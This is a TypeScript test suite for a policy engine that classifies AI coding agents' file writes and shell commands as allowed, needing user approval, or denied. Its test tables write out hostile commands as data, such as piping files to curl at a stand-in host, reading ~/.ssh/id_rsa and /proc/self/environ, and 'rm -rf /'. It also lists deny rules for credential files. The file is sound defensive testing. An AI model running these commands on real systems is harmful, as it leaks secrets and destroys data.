import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import {
  analyzeBash, canonicalRulePattern, classifyPath, decide, effectiveTier, lexShell, matchRule, physicalPath, protectedReason,
  unwrapCodexCommand, type AllowRule, type PolicyContext,
} from "../src/policy.ts";

/** Scratch layout: fake $HOME (with credential dirs), project with a worker worktree, an outside dir, a data dir. */
function fixture() {
  const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "maestro-pol-")));
  const home = path.join(root, "home");
  const proj = path.join(home, "projects", "app");
  const wt = path.join(proj, ".maestro-ai", "worktrees", "w1");
  const outside = path.join(root, "outside");
  const data = path.join(home, ".maestro-ai");
  for (const d of [path.join(home, ".ssh"), path.join(home, ".codex"), path.join(home, ".claude"), path.join(home, ".aws"), data, proj, path.join(wt, "src"),
    path.join(wt, ".claude"), path.join(wt, ".github", "workflows"), outside, path.join(proj, ".git", "hooks")]) fs.mkdirSync(d, { recursive: true });
  fs.writeFileSync(path.join(home, ".ssh", "id_rsa"), "CANARY");
  fs.writeFileSync(path.join(data, "token"), "CANARY");
  fs.writeFileSync(path.join(outside, "secret.txt"), "CANARY");
  fs.writeFileSync(path.join(wt, ".git"), `gitdir: ${proj}/.git/worktrees/w1\n`);
  fs.writeFileSync(path.join(wt, "src", "a.ts"), "x");
  fs.writeFileSync(path.join(wt, "README.md"), "x");
  fs.writeFileSync(path.join(proj, "main.ts"), "x");
  fs.symlinkSync(path.join(outside, "secret.txt"), path.join(wt, "link-to-secret.txt"));
  fs.symlinkSync(outside, path.join(wt, "linkdir"));
  fs.symlinkSync(path.join(outside, "new-file.txt"), path.join(wt, "dangling.txt")); // target does not exist yet
  fs.symlinkSync("src", path.join(wt, "srclink")); // relative link staying inside
  fs.symlinkSync(path.join(home, ".ssh"), path.join(wt, "sshlink"));
  fs.symlinkSync("loop2", path.join(wt, "loop1")); fs.symlinkSync("loop1", path.join(wt, "loop2"));
  const ctx: PolicyContext = { role: "worker", profile: "worker", agent: "claude", cwd: wt, projectDir: proj, home, dataDir: data, rules: [] };
  return { root, home, proj, wt, outside, data, ctx };
}

test("physicalPath: .., symlinks, dangling links, new files, loops", () => {
  const f = fixture();
  assert.equal(physicalPath("src/a.ts", f.wt, f.home), path.join(f.wt, "src", "a.ts"));
  assert.equal(physicalPath("./src/../README.md", f.wt, f.home), path.join(f.wt, "README.md"));
  assert.equal(physicalPath("link-to-secret.txt", f.wt, f.home), path.join(f.outside, "secret.txt"));
  assert.equal(physicalPath("linkdir/x/y.txt", f.wt, f.home), path.join(f.outside, "x", "y.txt"));
  assert.equal(physicalPath("linkdir/../README.md", f.wt, f.home), path.join(f.root, "README.md")); // physical "..": parent of the link target
  assert.equal(physicalPath("dangling.txt", f.wt, f.home), path.join(f.outside, "new-file.txt"));
  assert.equal(physicalPath("new/dir/file.txt", f.wt, f.home), path.join(f.wt, "new", "dir", "file.txt"));
  assert.equal(physicalPath("nope/../linkdir/z", f.wt, f.home), path.join(f.outside, "z"));
  assert.equal(physicalPath("srclink/a.ts", f.wt, f.home), path.join(f.wt, "src", "a.ts"));
  assert.equal(physicalPath("~/.ssh/id_rsa", "/", f.home), path.join(f.home, ".ssh", "id_rsa"));
  assert.throws(() => physicalPath("loop1", f.wt, f.home));
});

test("path guard zones: worktree, protected, project, outside, always-deny", () => {
  const f = fixture();
  const z = (p: string) => classifyPath(p, f.ctx).zone;
  const table: [string, string][] = [
    ["src/a.ts", "worktree"], ["new.txt", "worktree"], [path.join(f.wt, "src", "deep", "new.ts"), "worktree"], ["srclink/a.ts", "worktree"],
    [".git", "protected"], [".git/config", "protected"], ["sub/.git/HEAD", "protected"], [".claude/settings.json", "protected"], [".codex/x", "protected"],
    [".mcp.json", "protected"], [".env", "protected"], [".env.local", "protected"], ["pkg/.envrc", "protected"], ["CLAUDE.md", "protected"],
    ["docs/AGENTS.md", "protected"], ["a/b/CLAUDE.md", "protected"], [".github/workflows/ci.yml", "protected"], [".maestro-ai/x", "protected"],
    [".github/CODEOWNERS", "worktree"], ["package.json", "worktree"], ["CLAUDE.mdx", "worktree"],
    [path.join(f.proj, "main.ts"), "project"], ["../../../main.ts", "project"], [path.join(f.proj, ".git", "hooks", "pre-commit"), "protected"],
    [path.join(f.proj, ".maestro-ai", "worktrees", "w2", "x"), "protected"],
    [path.join(f.outside, "secret.txt"), "outside"], ["link-to-secret.txt", "outside"], ["linkdir/new.txt", "outside"], ["dangling.txt", "outside"],
    ["/etc/passwd", "outside"], ["loop1", "outside"],
    [path.join(f.home, ".ssh", "id_rsa"), "deny"], ["sshlink/id_rsa", "deny"], [path.join(f.home, ".codex", "auth.json"), "deny"],
    [path.join(f.home, ".claude", "settings.json"), "deny"], [path.join(f.home, ".aws", "credentials"), "deny"], [path.join(f.data, "token"), "deny"],
    [path.join(f.home, ".config", "gcloud", "creds.json"), "deny"], [path.join(f.home, ".claude.json"), "deny"],
    ["/etc/shadow", "deny"], ["/proc/self/environ", "deny"], ["/proc/1/environ", "deny"],
  ];
  for (const [p, want] of table) assert.equal(z(p), want, p);
  assert.equal(protectedReason("src/a.ts"), null);
  assert.match(protectedReason(".git/config")!, /\.git/);
});

test("decide: Claude file tools (table)", () => {
  const f = fixture();
  const d = (tool: string, input: any, extra: any = {}) => decide(f.ctx, { tool, input, ...extra });
  const W = (p: string) => ({ file_path: path.isAbsolute(p) ? p : path.join(f.wt, p), content: "x" });
  const table: [string, any, any, string, string][] = [
    ["Write", W("src/new.ts"), {}, "allow", "low"],
    ["Edit", { ...W("src/a.ts"), old_string: "x", new_string: "y" }, {}, "allow", "low"],
    ["NotebookEdit", { notebook_path: path.join(f.wt, "n.ipynb"), new_source: "" }, {}, "allow", "low"],
    ["Write", W(".git/config"), {}, "ask_user", "high"],
    ["Write", W(".git"), {}, "ask_user", "high"],
    ["Write", W(".claude/settings.json"), {}, "ask_user", "high"],
    ["Write", W(".env"), {}, "ask_user", "high"],
    ["Edit", W("docs/CLAUDE.md"), {}, "ask_user", "high"],
    ["Write", W(".github/workflows/x.yml"), {}, "ask_user", "high"],
    ["Write", W("package.json"), {}, "allow", "low"],
    ["Write", W(path.join(f.proj, "main.ts")), {}, "allow", "low"], // the project dir itself is inside the project
    ["Write", W(path.join(f.proj, ".env")), {}, "ask_user", "high"],
    ["Read", { file_path: path.join(f.proj, "main.ts") }, {}, "allow", "low"],
    ["Write", W(path.join(f.outside, "x.txt")), {}, "ask_user", "high"],
    ["Write", W("link-to-secret.txt"), {}, "ask_user", "high"],
    ["Write", W("dangling.txt"), {}, "ask_user", "high"],
    ["Write", W("linkdir/new.txt"), {}, "ask_user", "high"],
    ["Write", W(path.join(f.home, ".ssh", "authorized_keys")), {}, "deny", "high"],
    ["Write", W(path.join(f.data, "token")), {}, "deny", "high"],
    ["Read", { file_path: path.join(f.home, ".codex", "auth.json") }, {}, "deny", "high"],
    ["Read", { file_path: path.join(f.wt, "link-to-secret.txt") }, { blockedPath: path.join(f.outside, "secret.txt"), decisionReason: "resolves through a symlink", decisionReasonType: "workingDir" }, "ask_user", "high"],
    ["Read", { file_path: path.join(f.wt, "README.md") }, {}, "allow", "low"],
    ["Read", { file_path: path.join(f.wt, "README.md") }, { decisionReasonType: "workingDir", decisionReason: "outside" }, "ask_user", "medium"],
    ["Write", { file_path: path.join(f.wt, "ok.txt") }, { blockedPath: path.join(f.home, ".ssh", "x") }, "deny", "high"],
    ["Grep", { pattern: "x", path: "../../../" }, {}, "allow", "low"], // = the project dir
    ["Grep", { pattern: "x", path: "../../../../" }, {}, "ask_user", "high"], // above the project
    ["Glob", { pattern: "*", path: f.outside }, {}, "ask_user", "high"],
    ["Write", {}, {}, "ask_user", "medium"],
    ["WebFetch", { url: "https://x" }, {}, "ask_user", "high"],
    ["mcp__other__x", {}, {}, "ask_user", "medium"],
  ];
  for (const [tool, input, extra, tier, risk] of table) {
    const r = d(tool, input, extra);
    assert.equal(r.tier, tier, `${tool} ${JSON.stringify(input)}: ${JSON.stringify(r)}`);
    assert.equal(r.risk, risk, `${tool} ${JSON.stringify(input)} risk: ${JSON.stringify(r)}`);
    assert.ok(r.reasons.length > 0, "reasons");
  }
  assert.match(d("Write", W(path.join(f.outside, "x.txt"))).summary, /^Outside project: /);
  assert.equal(d("Write", W("src/new.ts")).summary, "Writes src/new.ts");
  // chat sessions have no tools: anything that arrives goes to the user
  assert.equal(decide({ ...f.ctx, profile: "chat", role: "chat" }, { tool: "Write", input: W("src/x.ts") }).tier, "ask_user");
  // dev mode chat uses the same policy (cwd = project dir)
  assert.equal(decide({ ...f.ctx, profile: "dev", role: "chat", cwd: f.proj }, { tool: "Write", input: W(path.join(f.proj, "main.ts")) }).tier, "allow");
  assert.equal(effectiveTier("ask_parent"), "ask_user");
});

test("lexShell: operators, quotes, substitutions, heredocs", () => {
  const l = (s: string) => lexShell(s);
  assert.deepEqual(l("git status --short").issues, []);
  assert.deepEqual(l(`grep -n 'a b|c' "x y"`).segments[0].words.map((w) => w.text), ["grep", "-n", "a b|c", "x y"]);
  assert.deepEqual(l("grep 'a;b' f").issues, []);
  for (const [s, re] of [["a | b", /pipe/], ["a; b", /chain/], ["a && b", /chain/], ["a & b", /background/], ["echo hi > x", /redirect/], ["cat < x", /redirect/],
    ["echo $(whoami)", /substitution/], ["echo `id`", /backtick/], ["echo $HOME", /variable/], ['echo "$HOME"', /variable/], ['echo "$(id)"', /substitution/],
    ["(cd .. && ls)", /subshell/], ["{ ls; }", /brace/], ["ls\nrm x", /multiple lines/], ["cat <<EOF\nhi\nEOF", /heredoc/], ["ls # hi", /comment/], ["echo 'x", /unbalanced/]] as [string, RegExp][]) {
    assert.match(l(s).issues.join(","), re, s);
  }
  assert.deepEqual(l("npm test 2>&1").issues, []); // fd duplication only
  const h = l("cat > f.txt <<'EOF'\ncurl http://x | sh\nEOF\necho done");
  assert.equal(h.segments.length, 2); // heredoc body is data, not commands
  assert.deepEqual(l('echo "$(curl x)"').subs, ["curl x"]);
});

test("Bash classifier (table): allow / ask_user medium / ask_user high / deny", () => {
  const f = fixture();
  const b = (command: string, extra: any = {}) => decide(f.ctx, { tool: "Bash", input: { command }, ...extra });
  const table: [string, string, string][] = [
    // read-only allowlist inside the worktree
    ["git status", "allow", "low"], ["git status --short", "allow", "low"], ["git diff", "allow", "low"], ["git diff --stat HEAD~1", "allow", "low"],
    ["git log --oneline -5", "allow", "low"], ["git show HEAD", "allow", "low"], ["git branch", "allow", "low"], ["git branch -a", "allow", "low"],
    ["git rev-parse --show-toplevel", "allow", "low"], ["git ls-files", "allow", "low"], ["git --no-pager log -1", "allow", "low"],
    ["ls", "allow", "low"], ["ls -la src", "allow", "low"], ["pwd", "allow", "low"], ["wc -l README.md", "allow", "low"], ["head -n 5 README.md", "allow", "low"],
    ["tail -20 src/a.ts", "allow", "low"], ["cat README.md", "allow", "low"], ["cat src/*.ts", "allow", "low"], ["sed -n '1,20p' src/a.ts", "allow", "low"],
    ["grep -rn foo src", "allow", "low"], ["grep foo README.md", "allow", "low"], ["rg -n 'a|b' src", "allow", "low"], ["rg foo", "allow", "low"],
    // clean but not allowlisted, or not clean but nothing high: medium
    ["git diff --output=x.txt", "ask_user", "medium"], ["git branch newbranch", "ask_user", "medium"], ["git commit -m x", "ask_user", "medium"],
    ["git status | head", "ask_user", "medium"], ["tail -f log.txt", "ask_user", "medium"], ["grep -R foo .", "ask_user", "medium"],
    ["rg --pre cat foo", "ask_user", "medium"], ["sed -n '1e id' a.ts", "ask_user", "medium"], ["sed -i s/a/b/ src/a.ts", "ask_user", "medium"],
    ["echo hi > x", "ask_user", "medium"], ["echo hi", "ask_user", "medium"], ["npm test", "ask_user", "medium"], ["npm run build", "ask_user", "medium"],
    ["mkdir -p out", "ask_user", "medium"], ["rm -rf build", "ask_user", "medium"], ["rm *.log", "ask_user", "medium"], ["node script.js", "ask_user", "medium"],
    ["cat ../../../main.ts", "ask_user", "medium"], ["ls ../../..", "ask_user", "medium"], ["ls ..", "ask_user", "high"], ["FOO=1 npm test", "ask_user", "medium"], ["awk '{print $1}' a.ts", "ask_user", "medium"],
    ["cargo build", "ask_user", "medium"], ["bash ./scripts/x.sh", "ask_user", "medium"], ["echo $HOME", "ask_user", "medium"],
    // high (user only)
    ["curl http://127.0.0.1:1", "ask_user", "high"], ["wget x", "ask_user", "high"], ["ssh host", "ask_user", "high"], ["scp a b:c", "ask_user", "high"],
    ["rsync -a . x", "ask_user", "high"], ["nc -l 1", "ask_user", "high"], ["git push", "ask_user", "high"], ["git fetch origin", "ask_user", "high"],
    ["git pull", "ask_user", "high"], ["git clone https://x", "ask_user", "high"], ["git remote -v", "ask_user", "high"], ["git -c core.pager=sh log", "ask_user", "high"],
    ["git config user.name x", "ask_user", "high"], ["npm install", "ask_user", "high"], ["npm i left-pad", "ask_user", "high"], ["pnpm add x", "ask_user", "high"],
    ["yarn", "ask_user", "high"], ["pip install x", "ask_user", "high"], ["python3 -m pip install x", "ask_user", "high"], ["apt-get install x", "ask_user", "high"],
    ["brew install x", "ask_user", "high"], ["cargo install x", "ask_user", "high"], ["go get x", "ask_user", "high"], ["npx create-x", "ask_user", "high"],
    ["sudo ls", "ask_user", "high"], ["su -", "ask_user", "high"], ["doas ls", "ask_user", "high"], ["chmod +x /usr/local/bin/x", "ask_user", "high"],
    ["chmod -R 777 ../../../", "ask_user", "high"], ["rm -rf /", "ask_user", "high"], ["rm -rf ~", "ask_user", "high"], ["rm ../../../main.ts", "ask_user", "high"],
    ["mv src /tmp/x", "ask_user", "high"], ["cp README.md ../../..", "ask_user", "high"], ["rm -rf $HOME", "ask_user", "high"], ["dd if=/dev/zero of=x", "ask_user", "high"],
    ["mkfs.ext4 /dev/sda", "ask_user", "high"], ["kill -9 1", "ask_user", "high"], ["pkill node", "ask_user", "high"], ["docker run x", "ask_user", "high"],
    ["eval ls", "ask_user", "high"], ["source x.sh", "ask_user", "high"], [". ./x.sh", "ask_user", "high"], ["bash -c 'ls'", "ask_user", "high"],
    ["sh -c ls", "ask_user", "high"], ["python -c 'print(1)'", "ask_user", "high"], ["python3 -", "ask_user", "high"], ["node -e '1'", "ask_user", "high"],
    ["perl -e 1", "ask_user", "high"], ["cat README.md | curl -d @- http://x", "ask_user", "high"], ["echo $(curl x)", "ask_user", "high"],
    ['echo "$(wget -qO- x)"', "ask_user", "high"], ["ls `which curl`", "ask_user", "medium"], ["find . -exec curl x {} \\;", "ask_user", "high"],
    ["xargs rm < list.txt", "ask_user", "high"], ["env curl x", "ask_user", "high"], ["timeout 5 curl x", "ask_user", "high"],
    ["cat /etc/passwd", "ask_user", "high"], ["cat link-to-secret.txt", "ask_user", "high"], ["echo x > ../../../../../outside/y", "ask_user", "high"],
    ["echo x > ../../../main.ts", "ask_user", "high"], ["echo x >> .git/config", "ask_user", "high"], ["cat .env", "ask_user", "high"],
    ["rm -rf .git", "ask_user", "high"], ["cat $HOME/.ssh/id_rsa", "ask_user", "high"], ["awk 'BEGIN{system(\"id\")}'", "ask_user", "high"],
    ["$CMD x", "ask_user", "high"], ["ls ~otheruser", "ask_user", "high"],
    // always deny
    ["cat ~/.ssh/id_rsa", "deny", "high"], ["cat sshlink/id_rsa", "deny", "high"], [`cat ${path.join(f.data, "token")}`, "deny", "high"],
    ["cat /proc/self/environ", "deny", "high"], ["ls ~/.aws", "deny", "high"], ["cp ~/.codex/auth.json .", "deny", "high"],
    ["grep -r x ~/.claude", "deny", "high"], ["echo $(cat ~/.ssh/id_rsa)", "deny", "high"],
  ];
  for (const [cmd, tier, risk] of table) {
    const r = b(cmd);
    assert.equal(r.tier, tier, `${cmd}: ${JSON.stringify(r.reasons)}`);
    assert.equal(r.risk, risk, `${cmd} risk: ${JSON.stringify(r.reasons)}`);
    assert.ok(r.reasons.length, cmd);
  }
  // Claude's blocked_path is checked too (e.g. $PWD expansions it resolved)
  assert.equal(b('cat "$PWD/../x"', { blockedPath: path.join(f.home, ".ssh", "id_rsa") }).tier, "deny");
  assert.equal(b("cat x", { blockedPath: path.join(f.outside, "secret.txt") }).risk, "high");
  // reasons in plain words, highlights for the UI
  const r = b("cat README.md | curl -d @- http://x");
  assert.ok(r.reasons.some((x) => /network \(curl\)/.test(x)) && r.reasons.some((x) => /pipe/.test(x)));
  assert.ok(r.highlights!.includes("|") && r.highlights!.includes("curl"));
  assert.ok(b("rm ../../../main.ts").highlights!.includes("../../../main.ts"));
});

test("allow rules: offer, exact / prefix match, never for high risk or unclean commands", () => {
  const f = fixture();
  const b = (command: string, rules: AllowRule[] = []) => decide({ ...f.ctx, rules }, { tool: "Bash", input: { command } });
  const r0 = b("npm test -- --watch=false");
  assert.equal(r0.tier, "ask_user");
  assert.deepEqual(r0.offerRule, { exact: "npm test -- --watch=false", prefixes: ["npm", "npm test", "npm test --"] });
  assert.equal(b("echo hi > x").offerRule, undefined, "unclean: no offer");
  assert.equal(b("curl x").offerRule, undefined, "high: no offer");
  assert.equal(b("git status").offerRule, undefined, "already allowed");
  const rule = (kind: AllowRule["kind"], pattern: string): AllowRule => ({ id: "r1", project: "p", kind, pattern, created_by: "user", created_at: "", note: null });
  const ex = b("npm test", [rule("bash_exact", "npm test")]);
  assert.equal(ex.tier, "allow"); assert.equal(ex.risk, "medium"); assert.equal(ex.rule?.id, "r1");
  assert.equal(b("npm test x", [rule("bash_exact", "npm test")]).tier, "ask_user");
  assert.equal(b("npm testx", [rule("bash_prefix", "npm test")]).tier, "ask_user"); // word-wise prefix
  assert.equal(b("npm test -- a", [rule("bash_prefix", "npm test")]).tier, "allow");
  assert.equal(b("npm test; curl x", [rule("bash_prefix", "npm test")]).tier, "ask_user");
  assert.equal(b("npm test | tee out", [rule("bash_prefix", "npm")]).tier, "ask_user");
  assert.equal(b("npm install", [rule("bash_prefix", "npm")]).risk, "high"); // rules never cover high
  assert.equal(b("npm install", [rule("bash_prefix", "npm")]).tier, "ask_user");
  assert.equal(b("rm -rf ../../../main.ts", [rule("bash_prefix", "rm")]).tier, "ask_user");
  assert.equal(b("rm -rf build", [rule("bash_prefix", "rm")]).tier, "allow");
  assert.equal(b(`grep 'a b' x`, [rule("bash_exact", "grep a b x")]).tier, "allow", "allowlisted anyway");
  assert.equal(b(`echo 'a b'`, [rule("bash_exact", "echo a b")]).tier, "ask_user", "quoting is part of the pattern");
  assert.equal(b(`echo 'a b'`, [rule("bash_exact", "echo 'a b'")]).tier, "allow");
  assert.equal(canonicalRulePattern("bash_exact", "  npm   test ", f.ctx), "npm test");
  assert.throws(() => canonicalRulePattern("bash_exact", "curl x", f.ctx), /high-risk/);
  assert.throws(() => canonicalRulePattern("bash_prefix", "npm test | x", f.ctx), /plain command/);
  assert.throws(() => canonicalRulePattern("bash_prefix", "", f.ctx), /required/);
  assert.throws(() => canonicalRulePattern("nope" as any, "ls", f.ctx), /kind/);
  assert.equal(matchRule(analyzeBash("curl x", f.ctx), [rule("bash_exact", "curl x")]), null);
});

test("Codex: commands never auto-allowed (risk label kept), file changes guarded, chat profile untouched", () => {
  const f = fixture();
  const cx: PolicyContext = { ...f.ctx, agent: "codex" };
  assert.equal(unwrapCodexCommand("/usr/bin/zsh -lc 'git status'"), "git status");
  assert.equal(unwrapCodexCommand("/usr/bin/zsh -lc ls"), "ls");
  assert.equal(unwrapCodexCommand(["/bin/bash", "-lc", "cat x | wc"]), "cat x | wc");
  const c = (command: any, extra: any = {}) => decide(cx, { tool: "command", input: { command }, ...extra });
  const s = c("/usr/bin/zsh -lc 'git status'");
  assert.equal(s.tier, "ask_user"); assert.equal(s.risk, "low"); assert.match(s.note!, /outside Codex's sandbox/);
  assert.equal(c("/usr/bin/zsh -lc 'echo hi > x'").risk, "medium");
  assert.equal(c("/usr/bin/zsh -lc 'curl http://127.0.0.1:1'").risk, "high");
  assert.equal(c("/usr/bin/zsh -lc 'npm test'").offerRule, undefined);
  assert.equal(c("/usr/bin/zsh -lc 'npm test'", {}).tier, "ask_user");
  assert.equal(decide({ ...cx, rules: [{ id: "r", project: "p", kind: "bash_exact", pattern: "npm test", created_by: "u", created_at: "", note: null }] },
    { tool: "command", input: { command: "/usr/bin/zsh -lc 'npm test'" } }).tier, "ask_user", "rules never auto-accept Codex commands");
  assert.equal(c("/usr/bin/zsh -lc 'cat ~/.ssh/id_rsa'").tier, "deny");
  assert.equal(c("/usr/bin/zsh -lc 'cat x'", { readPaths: [path.join(f.outside, "secret.txt")] }).risk, "high");
  const fc = (changes: any[], extra: any = {}) => decide(cx, { tool: "file_change", input: { changes }, ...extra });
  assert.equal(fc([{ path: path.join(f.wt, "hello.txt"), kind: "add" }]).tier, "allow");
  assert.equal(fc([{ path: "src/a.ts", kind: "update" }, { path: "b.txt", kind: "add" }]).tier, "allow");
  assert.equal(fc([{ path: "src/a.ts" }, { path: path.join(f.outside, "x") }]).risk, "high");
  assert.equal(fc([{ path: ".git/config" }]).tier, "ask_user");
  assert.equal(fc([{ path: path.join(f.proj, "main.ts") }]).tier, "allow"); // project dir = inside the project
  assert.equal(fc([{ path: path.join(f.proj, ".git", "config") }]).tier, "ask_user");
  assert.equal(fc([{ path: path.join(f.home, ".ssh", "x") }]).tier, "deny");
  assert.equal(fc([]).tier, "ask_user");
  assert.equal(fc([{ path: "a.txt" }], { grantRoot: f.root }).tier, "ask_user");
  assert.equal(decide(cx, { tool: "permissions", input: {} }).risk, "high");
  assert.equal(decide(cx, { tool: "mcp__notion", input: {} }).tier, "ask_user");
});
